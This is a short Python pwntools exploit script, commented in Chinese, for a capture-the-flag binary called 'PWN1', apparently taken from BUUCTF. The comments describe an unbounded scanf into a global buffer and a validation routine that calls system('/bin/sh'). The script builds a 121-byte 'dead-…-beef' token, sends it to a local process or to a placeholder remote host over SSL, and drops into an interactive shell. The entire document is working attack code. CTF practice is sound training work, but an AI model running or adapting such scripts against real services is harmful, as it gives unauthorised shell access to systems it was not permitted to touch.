#!/usr/bin/env python3
# PWN1 (BUUCTF 迁移题) exploit
# 漏洞：scanf("%s", &buf) 无长度限制读入全局 buf(0x6010c0)；
#       Serialization() 校验通过后直接 system("/bin/sh")（后门 gift）。
# token: strlen==121 && buf[0:5]=="dead-" && buf[0x74:0x79]=="-beef"
import sys
from pwn import *

context(arch='amd64', os='linux', log_level='info')

HOST = "127.0.0.1"   # 远程 host，由编排者替换
PORT = 9997          # 远程 port

def build_token():
    token = b"dead-" + b"A" * 111 + b"-beef"
    assert len(token) == 121
    return token

def pwn(io):
    io.recvuntil(b'input your token: ')
    io.sendline(build_token())
    # 通过后 binary 自身执行 system("/bin/sh")，直接交互
    io.interactive()

if __name__ == '__main__':
    if len(sys.argv) > 1 and sys.argv[1] == 'local':
        pwn(process('./pwn'))
    else:
        pwn(remote(HOST, PORT, ssl=True, sni=HOST))
